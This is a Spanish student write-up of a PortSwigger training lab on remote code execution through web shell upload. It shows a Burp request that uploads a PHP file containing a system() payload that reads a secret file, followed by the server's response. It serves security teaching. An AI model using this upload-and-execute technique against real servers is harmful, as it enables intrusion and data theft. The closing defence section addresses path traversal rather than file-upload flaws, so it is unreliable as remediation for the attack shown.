# Laboratorio: Web shell

## Requisitos previos

- Máquina GNU/Linux: portátil, máquina virtual, o PC laboratorio (Entrar con credencial LDAP, solo usar usuario `lsi` si es necesario, mediante el comando `su - lsi`).
- Editor de código. En Visual Studio Code, pulsando ctrl+mayus+v renderiza este archivo de manera amigable (Sobre todo para imágenes).
- Repositorio GitHub de asignatura: puedes subir los programas desarrollados en el laboratorio.
- Burp suite, Firefox + FoxyProxy, cuenta personal en PortSwigger (Ver laboratorio `SQL injection`). 

## Remote code execution via web shell upload

El objetivo de este laboratorio es leer `/home/carlos/secret` en el servidor mediante la ejecución remota de código (RCE). Concretamente, ejecuta una shell mediante PHP.  

Activar Burp suite y extensión FoxyProxy en Firefox. Mediante Firefox, logearse en [PortSwigger](https://portswigger.net) e ir a laboratorio [File upload vulnerabilities; Remote code execution via web shell upload](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload). Acceder al laboratorio:

![Web Shell Home](Web_shell_home.png)

Ir a `My account` y logearse con el usuario "wiener" y contraseña "peter":

![Web Shell My account](Web_shell_my_account.png)

Subir imagen `TEST.png`:

![Web shell TEST uploaded](Web_shell_TEST_uploaded.png)

![Web Shell TEST](Web_shell_TEST.png)

Abrir imagen en una pestaña nueva. Esto nos da la ruta completa de la imagen: `/files/avatars/TEST.png`. En Burp suite, abrir la petición `POST /my-account/avatar` y enviarla al Repeater:

![Web Shell avatar POST repeater](Web_shell_avatar_POST_repeater.png)

Cambiar `TEST.png` a `TEST.php` e introducir la instrucción PHP que ejecutará el comando Shell:

```
Content-Disposition: form-data; name="avatar"; filename="TEST.php"
Content-Type: image/png

<?php system('cat /home/carlos/secret'); ?>
PNG
...  
IMPORTANTE: <?php system('cat /home/carlos/secret'); ?> ES EL PAYLOAD, LA FUNCION SYSTEM HARÁ QUE AL CARGAR EL ARCHIVO PHP, SE EJECUTE EL COMANDO

```

Enviar la petición. Nos responde:

```
HTTP/2 200 OK
Date: Mon, 02 Nov 2026 16:40:36 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 129

The file avatars/TEST.php has been uploaded.<p><a href="/my-account" title="Return to previous page">« Back to My Account</a></p>
```

Volver al navegador, y volver a poner la URL de la imagen, pero con extensión `.php`: `/files/avatars/TEST.php`:

![Web Shell Secret](Web_shell_secret.png)

Al abrir el archivo lo ejecuta como si fuese PHP y lee el secreto. Copiar el secreto y meterlo en "Submit solution" de vuelta en el laboratorio. Debería contestar "Congratulations, you solved the lab!"


## Resultado

He hecho todos los pasos pero me dice todo el rato que es el secreto no es correcto, así se queda


## Cómo se evitaría

Para evitar que un atacante navegue por el sistema de archivos del servidor mediante **Path Traversal**, se pueden aplicar las siguientes defensas:

### Evitar nombres de archivo directos en la URL

La medida más segura es identificar los archivos mediante un ID numérico o un índice almacenado en una base de datos. Por ejemplo:

- `/image?id=27`

En lugar de utilizar el nombre físico del archivo:

- `filename=27.jpg`

El servidor traduce el ID internamente, por lo que el usuario no puede controlar directamente la ruta del archivo.

### Canonicalizar la ruta y validar el directorio base

Si es imprescindible recibir el nombre del archivo, el servidor debe:

1. Resolver la ruta absoluta y real del archivo en el disco. Para ello, hay que eliminar las secuencias `../`, los enlaces simbólicos y las posibles codificaciones mediante funciones nativas como `realpath()` en PHP o `Path.normalize()` y `getCanonicalPath()` en Java/Node.js.

2. Comprobar que la ruta final comienza exactamente por la carpeta pública permitida, por ejemplo `/var/www/images/`. Si la ruta sale de ese directorio, la petición se debe rechazar.

### Evitar decodificaciones múltiples

Hay que asegurarse de que la aplicación no decodifique parámetros que el servidor web (Apache/Nginx) o el framework ya hayan decodificado previamente.

### Aplicar el principio de mínimo privilegio

El proceso del servidor web debe ejecutarse con un usuario del sistema operativo con permisos restringidos. De este modo, aunque exista un fallo, el usuario no tendrá permisos de lectura sobre archivos críticos del sistema.